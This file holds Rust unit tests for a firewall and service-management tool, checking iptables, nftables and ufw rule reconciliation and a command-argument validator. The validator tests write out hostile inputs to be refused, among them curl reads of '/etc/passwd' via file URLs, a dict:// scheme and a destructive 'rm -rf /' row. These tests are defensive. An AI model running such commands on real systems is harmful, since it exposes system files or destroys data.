    #[test]
    fn a9_validate_source_canonical_prefix_and_host_bits() {
        for bad in [
            "1.2.3.0/+24",
            "1.2.3.0/024",
            "1.2.3.0/33",
            "::1/+128",
            "1.2.3.0/",
        ] {
            assert!(validate_source(bad).is_err(), "{bad}");
        }
        assert_eq!(canonical_source("1.2.3.4/24").unwrap(), "1.2.3.0/24");
        assert_eq!(canonical_source("2001:db8::1/32").unwrap(), "2001:db8::/32");
        assert_eq!(canonical_source("1.2.3.4").unwrap(), "1.2.3.4");
        let spec = FwSpec::new(&[443], &["1.2.3.4/24".into(), "1.2.3.0/24".into()]).unwrap();
        assert_eq!(spec.allowed_sources, vec!["1.2.3.0/24".to_string()]);
    }
}

#[cfg(test)]
mod neon_ch_tests {
    use super::*;

    fn tmp(tag: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("abox-neon-ch-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("etc/ddr")).unwrap();
        dir
    }

    #[test]
    fn h05_curl_write_out_atfile_and_url_scheme_refused() {
        for bad in [
            vec!["curl", "-w", "@/tmp/fmt", "https://example.com/"],
            vec!["curl", "-w@/tmp/fmt", "https://example.com/"],
            vec!["curl", "-sw", "@/tmp/fmt", "https://example.com/"],
            vec!["curl", "-sw@/tmp/fmt", "https://example.com/"],
            vec!["curl", "--write-out", "@/tmp/fmt", "https://example.com/"],
            vec!["curl", "--write-out=@/tmp/fmt", "https://example.com/"],
            vec!["curl", "--url", "file:///etc/passwd"],
            vec!["curl", "--url=file:///etc/passwd"],
            vec!["curl", "--url", "file:/etc/passwd"],
            vec!["curl", "--url", "dict://127.0.0.1/"],
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?} must refuse");
        }
        for ok in [
            vec!["curl", "-w", "%{http_code}", "https://example.com/"],
            vec!["curl", "--url", "https://example.com/"],
            vec!["curl", "--url=https://example.com/"],
            vec!["curl", "--url", "example.com:8080/path"],
        ] {
            assert!(validate_argv(&ok).is_ok(), "{ok:?} must stay allowed");
        }
    }

    #[test]
    fn h07_openssl_sni_probe_non443_allowed() {
        let ok = [
            "openssl",
            "s_client",
            "-connect",
            "good.example.com:8443",
            "-servername",
            "good.example.com",
            "-alpn",
            "h2",
            "-verify_hostname",
            "good.example.com",
            "-verify_return_error",
        ];
        assert!(validate_argv(&ok).is_ok());
        for bad_connect in [
            "good.example.com:0",
            "good.example.com:65536",
            "good.example.com:08443",
            "evil.example.com:8443",
            "good.example.com:https",
            "-good.example.com:8443",
        ] {
            let mut bad = ok;
            bad[3] = bad_connect;
            assert!(validate_argv(&bad).is_err(), "{bad_connect} must refuse");
        }
    }

    #[test]
    fn c01_bootstrap_curl_config_shape_allowed_proxy_user_refused() {
        // The exact shape bootstrap_guard now builds (C-01).
        let ok = [
            "curl",
            "-s",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code}",
            "--max-time",
            "8",
            "--socks5-hostname",
            "127.0.0.1:1080",
            "--config",
            "-",
            "https://www.gstatic.com/generate_204",
        ];
        assert!(validate_argv(&ok).is_ok());
        let bad = [
            "curl",
            "--socks5-hostname",
            "127.0.0.1:1080",
            "--proxy-user",
            "u:p",
            "https://example.com/",
        ];
        assert!(validate_argv(&bad).is_err());
    }

    struct RestoreReader {
        seen: Vec<String>,
        log: Vec<String>,
    }
    impl Executor for RestoreReader {
        fn run_stdin(&mut self, argv: &[&str], _stdin: &[u8]) -> io::Result<String> {
            self.log.push(argv.join(" "));
            if argv.iter().any(|a| a.contains("-restore")) {
                let file = argv.last().unwrap();
                self.seen
                    .push(std::fs::read_to_string(file).unwrap_or_default());
            }
            Ok(String::new())
        }
        fn log(&self) -> Vec<String> {
            self.log.clone()
        }
    }

    #[test]
    fn c02_remove_partial_restore_reads_retained_plan() {
        let dir = tmp("c02");
        std::fs::write(
            dir.join(REGISTRY_REL),
            "# backend=iptables-nft\nspecified-ip|iptables-nft|443|tcp|203.0.113.7/32\nspecified-ip|iptables-nft|8443|tcp|203.0.113.7/32\n",
        )
        .unwrap();
        // Pre-removal plan on disk names BOTH ports.
        std::fs::write(
            dir.join("etc/ddr/iptables.v4"),
            "*filter\n-A ABOX -p tcp --dport 443 -j DROP\n-A ABOX -p tcp --dport 8443 -j DROP\nCOMMIT\n",
        )
        .unwrap();
        let spec = FwSpec::new(&[443], &["203.0.113.7/32".to_string()]).unwrap();
        let mut exec = RestoreReader {
            seen: Vec::new(),
            log: Vec::new(),
        };
        remove_firewall_live(
            &dir,
            FwBackend::Iptables(IptablesVariant::Nft),
            &spec,
            &mut exec,
        )
        .unwrap();
        assert!(!exec.seen.is_empty(), "restore never ran: {:?}", exec.log);
        for content in &exec.seen {
            assert!(
                content.contains("8443"),
                "retained missing at restore time: {content}"
            );
            assert!(
                !content.contains("--dport 443"),
                "C-02: restore read pre-removal plan: {content}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn h06_systemctl_timer_and_missing_binary_stop() {
        let dir = tmp("h06");
        std::fs::create_dir_all(dir.join("etc/systemd/system")).unwrap();
        std::fs::write(
            dir.join("etc/systemd/system/abox-acme-renew.timer"),
            "[Timer]\nOnCalendar=daily\n",
        )
        .unwrap();
        let mut exec = RecordExecutor::new();
        let r = systemctl(&dir, &mut exec, "enable", Some("abox-acme-renew.timer")).unwrap();
        assert_eq!(r.outcome, SvcOutcome::Done, "{r:?}");
        assert!(
            exec.log()
                .iter()
                .any(|l| l == "systemctl enable abox-acme-renew.timer"),
            "{:?}",
            exec.log()
        );
        // Missing unit/binary: stop/is-active still reach systemctl.
        std::fs::write(
            dir.join("etc/systemd/system/xray.service"),
            "[Service]\nExecStart=/usr/local/bin/xray run\n",
        )
        .unwrap();
        let mut exec = RecordExecutor::new();
        let r = systemctl(&dir, &mut exec, "stop", Some("xray")).unwrap();
        assert_eq!(r.outcome, SvcOutcome::Done, "stop stranded: {r:?}");
        assert!(exec
            .log()
            .iter()
            .any(|l| l == "systemctl stop xray.service"));
        let mut exec = RecordExecutor::new();
        let r = systemctl(&dir, &mut exec, "start", Some("xray")).unwrap();
        assert!(
            matches!(r.outcome, SvcOutcome::Skipped(_)),
            "start must gate: {r:?}"
        );
        let mut exec = RecordExecutor::new();
        let r = systemctl(&dir, &mut exec, "stop", Some("gone")).unwrap();
        assert_eq!(r.outcome, SvcOutcome::Done, "{r:?}");
        // OpenRC twin: missing init script, stop still execs.
        let mut exec = RecordExecutor::new();
        let r = openrc(&dir, &mut exec, "stop", "xray").unwrap();
        assert_eq!(r.outcome, SvcOutcome::Done, "{r:?}");
        assert!(
            exec.log().iter().any(|l| l == "rc-service xray stop"),
            "{:?}",
            exec.log()
        );
        let mut exec = RecordExecutor::new();
        let r = openrc(&dir, &mut exec, "start", "xray").unwrap();
        assert!(matches!(r.outcome, SvcOutcome::Skipped(_)), "{r:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
mod neon_v209_fw_tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;
    struct FakeExec {
        present: bool,
        calls: Vec<String>,
    }
    impl Executor for FakeExec {
        fn log(&self) -> Vec<String> {
            self.calls.clone()
        }
        fn run(&mut self, argv: &[&str]) -> io::Result<()> {
            self.calls.push(argv.join(" "));
            Ok(())
        }
        fn run_status(&mut self, argv: &[&str], _stdin: &[u8]) -> io::Result<(bool, String)> {
            self.calls.push(argv.join(" "));
            // jump prune reads -S INPUT; give it a first jump.
            if argv.contains(&"-S") && argv.contains(&"INPUT") {
                return Ok((true, "-P INPUT ACCEPT\n-A INPUT -j ABOX\n".into()));
            }
            if argv.first() == Some(&"nft") && argv.contains(&"list") {
                return Ok((
                    self.present,
                    if self.present {
                        "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  tcp dport { 443 } drop\n  udp dport { 443 } drop\n }\n}".into()
                    } else {
                        String::new()
                    },
                ));
            }
            Ok((self.present, String::new()))
        }
    }
    fn root(tag: &str, registry: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("abox-v209-fw-{tag}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(d.join("etc/ddr/fw")).unwrap();
        fs::write(d.join(REGISTRY_REL), registry).unwrap();
        d
    }
    #[test]
    fn m14_fw_reconcile_replays_missing_nft_table_only() {
        let r = root(
            "nft",
            "# backend=nftables\nspecified-ip|nftables|443|tcp|203.0.113.7/32\n",
        );
        let mut ex = FakeExec {
            present: false,
            calls: vec![],
        };
        let notes = fw_reconcile(&r, &mut ex);
        assert!(notes.iter().any(|n| n.contains("replayed")), "{notes:?}");
        assert!(
            ex.calls.iter().any(|c| c.starts_with("nft -f")),
            "{:?}",
            ex.calls
        );
        let mut ex2 = FakeExec {
            present: true,
            calls: vec![],
        };
        assert!(fw_reconcile(&r, &mut ex2).is_empty());
        assert!(!ex2.calls.iter().any(|c| c.starts_with("nft -f")));
        let _ = fs::remove_dir_all(&r);
    }
    #[test]
    fn m14_invalid_pending_rows_retained() {
        let rows = vec![
            "pending-post|rm|-rf|/".to_string(),
            "pending-post|nft|delete|table|inet|abox".to_string(),
            "other".to_string(),
        ];
        assert_eq!(
            invalid_pending_rows(&rows),
            vec!["pending-post|rm|-rf|/".to_string()]
        );
    }
}

#[cfg(test)]
mod round2_live {
    use super::*;
    #[test]
    fn r2_3_empty_abox_chain_not_present() {
        assert!(!iptables_chain_present(
            "-N ABOX\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(!iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp --dport 443 -j DROP\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp -m tcp --dport 443 -j DROP\n-A ABOX -p udp -m udp --dport 443 -j DROP\n-A ABOX -j RETURN\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(!nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        // drop only in a comment / accept verdict does not count
        assert!(!nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  tcp dport { 443 } accept comment \"drop\"\n  udp dport { 443 } accept\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  ip saddr { 203.0.113.7 } tcp dport { 443 } accept\n  tcp dport { 443 } drop\n  udp dport { 443 } drop\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
    }
    #[test]
    fn s2_1_jump_with_match_recognised() {
        assert!(is_abox_jump("-A INPUT -j ABOX"));
        assert!(is_abox_jump("-A INPUT -m comment --comment x -j ABOX"));
        assert!(!is_abox_jump("-A INPUT -p tcp --dport 443 -j ACCEPT"));
        assert!(!is_abox_jump("-A INPUT -j ABOX2"));
    }

    #[test]
    fn s3_1_fw_order_accept_before_drop_not_present() {
        // Unconditional ACCEPT ahead of DROP bypasses restriction.
        assert!(!iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp --dport 443 -j ACCEPT\n-A ABOX -p tcp --dport 443 -j DROP\n-A ABOX -p udp --dport 443 -j DROP\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        // RETURN ahead of DROP likewise; source-restricted DROP
        // is not an unconditional drop.
        assert!(!iptables_chain_present(
            "-N ABOX\n-A ABOX -j RETURN\n-A ABOX -p tcp --dport 443 -j DROP\n-A ABOX -p udp --dport 443 -j DROP\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(!iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp -s 203.0.113.7/32 --dport 443 -j DROP\n-A ABOX -p udp --dport 443 -j DROP\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        // Generated shape: allowlist ACCEPTs, then DROPs, RETURN.
        assert!(iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp -s 203.0.113.7/32 --dport 443 -j ACCEPT\n-A ABOX -p udp -s 203.0.113.7/32 --dport 443 -j ACCEPT\n-A ABOX -p tcp --dport 443 -j DROP\n-A ABOX -p udp --dport 443 -j DROP\n-A ABOX -j RETURN\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        // ssh tcp accept exempt only for the ssh port.
        assert!(iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp --dport 22 -j ACCEPT\n-A ABOX -p tcp --dport 22 -j DROP\n-A ABOX -p udp --dport 22 -j DROP\n",
            &[(22, vec![])],
            &[22]
        ));
        assert!(!nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  tcp dport { 443 } accept\n  tcp dport { 443 } drop\n  udp dport { 443 } drop\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(!nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  ip saddr { 203.0.113.7 } tcp dport { 443 } drop\n  udp dport { 443 } drop\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  tcp dport 22 accept comment \"abox-ssh\"\n  ip saddr { 203.0.113.7 } tcp dport { 443 } accept\n  tcp dport { 443 } drop\n  udp dport { 443 } drop\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
    }
}

#[cfg(test)]
mod round4_live {
    use super::*;
    #[test]
    fn r4_1_restricted_drop_and_foreign_jump_not_present() {
        // iface-restricted DROP is not the unconditional drop.
        assert!(!iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp --dport 443 -i lo -j DROP\n-A ABOX -p udp --dport 443 -j DROP\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        // dest/sport/conntrack-restricted DROP likewise.
        for extra in [
            "-d 192.0.2.1",
            "--sport 12345",
            "-m conntrack --ctstate NEW",
        ] {
            assert!(
                !iptables_chain_present(
                    &format!(
                        "-N ABOX\n-A ABOX -p tcp {extra} --dport 443 -j DROP\n-A ABOX -p udp --dport 443 -j DROP\n"
                    ),
                    &[(443, vec!["203.0.113.7".to_string()])],
                    &[22]
                ),
                "{extra}"
            );
        }
        // Foreign jump/goto ahead of the DROP can ACCEPT first.
        assert!(!iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp --dport 443 -j OTHER\n-A ABOX -p tcp --dport 443 -j DROP\n-A ABOX -p udp --dport 443 -j DROP\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(!iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp --dport 443 -g OTHER\n-A ABOX -p tcp --dport 443 -j DROP\n-A ABOX -p udp --dport 443 -j DROP\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        // Generated shape (-m tcp spelling from -S) still present.
        assert!(iptables_chain_present(
            "-N ABOX\n-A ABOX -p tcp -m tcp --dport 22 -j ACCEPT\n-A ABOX -p tcp -s 203.0.113.7/32 -m tcp --dport 443 -j ACCEPT\n-A ABOX -p udp -s 203.0.113.7/32 -m udp --dport 443 -j ACCEPT\n-A ABOX -p tcp -m tcp --dport 443 -j DROP\n-A ABOX -p udp -m udp --dport 443 -j DROP\n-A ABOX -j RETURN\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        // nft: iifname-restricted drop, jump-before-drop, and
        // drop only in a later chain are not present.
        assert!(!nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  iifname \"lo\" tcp dport 443 drop\n  udp dport 443 drop\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(!nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  tcp dport 443 jump other\n  tcp dport 443 drop\n  udp dport 443 drop\n }\n chain other {\n  accept\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        assert!(!nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n }\n chain other {\n  tcp dport 443 drop\n  udp dport 443 drop\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
        // nft generated shape still present.
        assert!(nft_chain_present(
            "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  tcp dport 22 accept comment \"abox-ssh\"\n  ip saddr { 203.0.113.7 } tcp dport { 443 } accept\n  ip saddr { 203.0.113.7 } udp dport { 443 } accept\n  tcp dport { 443 } drop\n  udp dport { 443 } drop\n }\n}\n",
            &[(443, vec!["203.0.113.7".to_string()])],
            &[22]
        ));
    }
}

#[cfg(test)]
mod round5_live {
    use super::*;
    const HDR: &str = "  type filter hook input priority -10; policy accept;\n";
    const DROPS: &str = "  tcp dport 443 drop\n  udp dport 443 drop\n";
    #[test]
    fn r5_1_prefixed_chain_and_wrong_hook_not_present() {
        // Same-prefix chain first, real input empty: drops are
        // not on the input path.
        for other in ["input2", "input-foo", "input_old"] {
            let out = format!(
                "table inet abox {{\n chain {other} {{\n{DROPS} }}\n chain input {{\n{HDR} }}\n}}\n"
            );
            assert!(
                !nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
                "{other}: {out}"
            );
        }
        // Hook moved off input, or priority changed: not the
        // generated base chain, replay must run.
        for hdr in [
            "  type filter hook output priority -10; policy accept;\n",
            "  type filter hook forward priority -10; policy accept;\n",
            "  type filter hook input priority 0; policy accept;\n",
            "  type filter hook input priority -100; policy accept;\n",
        ] {
            let out = format!("table inet abox {{\n chain input {{\n{hdr}{DROPS} }}\n}}\n");
            assert!(
                !nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
                "{hdr}: {out}"
            );
        }
        // No base-chain header at all: a regular chain named
        // input is not hooked into the packet path.
        let out = format!("table inet abox {{\n chain input {{\n{DROPS} }}\n}}\n");
        assert!(
            !nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
            "{out}"
        );
        // Generated shape still present.
        let out = format!("table inet abox {{\n chain input {{\n{HDR}{DROPS} }}\n}}\n");
        assert!(
            nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
            "{out}"
        );
    }
}

#[cfg(test)]
mod round6_live {
    use super::*;
    const HDR: &str = "  type filter hook input priority -10; policy accept;\n";
    const DROPS: &str = "  tcp dport { 443 } drop\n  udp dport { 443 } drop\n";
    fn wrap(body: &str) -> String {
        format!("table inet abox {{\n chain input {{\n{body} }}\n}}\n")
    }
    #[test]
    fn r6_1_comment_dormant_unknown_not_present() {
        // Comment impersonating the header must not skip ACCEPTs.
        let out = wrap(&format!(
            "{HDR}  tcp dport 443 accept comment \"x type filter hook input priority -10 y\"\n  udp dport 443 accept comment \"x type filter hook input priority -10 y\"\n{DROPS}"
        ));
        assert!(
            !nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
            "{out}"
        );
        // No real header; comment alone must not mint header_ok.
        let out = wrap(&format!(
            "  tcp dport 443 accept comment \"x type filter hook input priority -10 y\"\n{DROPS}"
        ));
        assert!(
            !nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
            "{out}"
        );
        // Dormant table: restriction not evaluated.
        let out =
            format!("table inet abox {{\n flags dormant\n chain input {{\n{HDR}{DROPS} }}\n}}\n");
        assert!(
            !nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
            "{out}"
        );
        // Any unknown/comment/extra line anywhere: not present.
        for out in [
            wrap(&format!("{HDR}  tcp dport 443 drop comment \"mine\"\n  udp dport 443 drop\n")),
            wrap(&format!("{HDR}  counter packets 1 bytes 2\n{DROPS}")),
            wrap(&format!("{HDR}{DROPS}  # hello\n")),
            wrap(&format!("  type filter hook input priority -10; policy accept; comment \"x\"\n{DROPS}")),
            wrap(&format!("  type filter hook input priority -10; policy drop;\n{DROPS}")),
            format!("table inet abox {{\n chain input {{\n{HDR}{DROPS} }}\n chain other {{\n  accept\n }}\n}}\n"),
            format!("table inet abox {{\n chain input {{\n{HDR}{DROPS} }}\n}}\njunk\n"),
            format!("chain input {{\n{HDR}{DROPS}}}\n"),
        ] {
            assert!(!nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]), "{out}");
        }
        // Exact generated shape still present.
        let out = wrap(&format!(
            "{HDR}  tcp dport 22 accept comment \"abox-ssh\"\n  ip saddr {{ 203.0.113.7 }} tcp dport {{ 443 }} accept\n  ip saddr {{ 203.0.113.7 }} udp dport {{ 443 }} accept\n{DROPS}"
        ));
        assert!(
            nft_chain_present(&out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
            "{out}"
        );
        // Real nft tab-per-level indent, bare saddr form.
        let out = "table inet abox {\n\tchain input {\n\t\ttype filter hook input priority -10; policy accept;\n\t\ttcp dport 22 accept comment \"abox-ssh\"\n\t\tip saddr 203.0.113.7 tcp dport { 443 } accept\n\t\tudp dport { 443 } drop\n\t\ttcp dport { 443 } drop\n\t}\n}\n";
        assert!(
            nft_chain_present(out, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
            "{out}"
        );
        // Mixed indent schemes are unknown: not present.
        let mixed = out.replace("\t\ttcp dport { 443 } drop", "  tcp dport { 443 } drop");
        assert!(
            !nft_chain_present(&mixed, &[(443, vec!["203.0.113.7".to_string()])], &[22]),
            "{mixed}"
        );
    }
}

#[cfg(test)]
mod v230_tests {
    use super::*;

    fn allowed443() -> Vec<(u16, Vec<String>)> {
        vec![(443, vec!["203.0.113.7".to_string()])]
    }

    #[test]
    fn v230_c6_wide_allow_not_present() {
        // Two /1 ACCEPTs cover the world; registry allows only
        // 203.0.113.7. Presence must fail so reconcile replays.
        let ipt = "-N ABOX\n\
            -A ABOX -p tcp -s 0.0.0.0/1 --dport 443 -j ACCEPT\n\
            -A ABOX -p tcp -s 128.0.0.0/1 --dport 443 -j ACCEPT\n\
            -A ABOX -p udp -s 0.0.0.0/1 --dport 443 -j ACCEPT\n\
            -A ABOX -p tcp --dport 443 -j DROP\n\
            -A ABOX -p udp --dport 443 -j DROP\n\
            -A ABOX -j RETURN\n";
        assert!(!iptables_chain_present(ipt, &allowed443(), &[22]));
        // Exact generated shape still present (/32 echo of host).
        let ok = "-N ABOX\n\
            -A ABOX -p tcp -s 203.0.113.7/32 --dport 443 -j ACCEPT\n\
            -A ABOX -p udp -s 203.0.113.7/32 --dport 443 -j ACCEPT\n\
            -A ABOX -p tcp --dport 443 -j DROP\n\
            -A ABOX -p udp --dport 443 -j DROP\n\
            -A ABOX -j RETURN\n";
        assert!(iptables_chain_present(ok, &allowed443(), &[22]));
        // nft wide set likewise.
        let nft = "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  ip saddr { 0.0.0.0/1, 128.0.0.0/1 } tcp dport { 443 } accept\n  tcp dport { 443 } drop\n  udp dport { 443 } drop\n }\n}\n";
        assert!(!nft_chain_present(nft, &allowed443(), &[22]));
        let nft_ok = "table inet abox {\n chain input {\n  type filter hook input priority -10; policy accept;\n  ip saddr { 203.0.113.7 } tcp dport { 443 } accept\n  ip saddr { 203.0.113.7 } udp dport { 443 } accept\n  tcp dport { 443 } drop\n  udp dport { 443 } drop\n }\n}\n";
        assert!(nft_chain_present(nft_ok, &allowed443(), &[22]));
    }

    #[test]
    fn v230_c7_ufw_allow_port_reasserts_deny() {
        let r = std::env::temp_dir().join(format!(
            "abox-v230-ufw-{}-{:x}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or(0)
        ));
        let _ = std::fs::remove_dir_all(&r);
        std::fs::create_dir_all(r.join("etc/ddr")).unwrap();
        std::fs::write(
            r.join(REGISTRY_REL),
            "# backend=ufw\nspecified-ip|ufw|443|tcp|203.0.113.7\n",
        )
        .unwrap();
        // Live ufw flushed externally: status active, no rules.
        let mut rec = RecordExecutor::new().respond("ufw status", "Status: active\n");
        allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".to_string(), "tcp".to_string())],
            &mut rec,
        )
        .unwrap();
        let log = rec.log();
        let deny_at = log
            .iter()
            .position(|l| l.contains("prepend deny") && l.contains("443"));
        let allow_at = log
            .iter()
            .position(|l| l.contains("allow") && l.contains("A-Box-443-tcp"));
        assert!(
            deny_at.is_some(),
            "ufw deny not re-asserted before allowPort: {log:?}"
        );
        assert!(
            deny_at < allow_at,
            "deny re-assert must precede appended allow: {log:?}"
        );
        // Source allows re-asserted above the deny (prepended
        // after it), so specified IPs are not locked out.
        let src_at = log
            .iter()
            .position(|l| l.contains("prepend allow") && l.contains("203.0.113.7"));
        assert!(
            src_at.is_some() && deny_at < src_at,
            "source allow not re-asserted above deny: {log:?}"
        );
        let _ = std::fs::remove_dir_all(&r);
    }
}
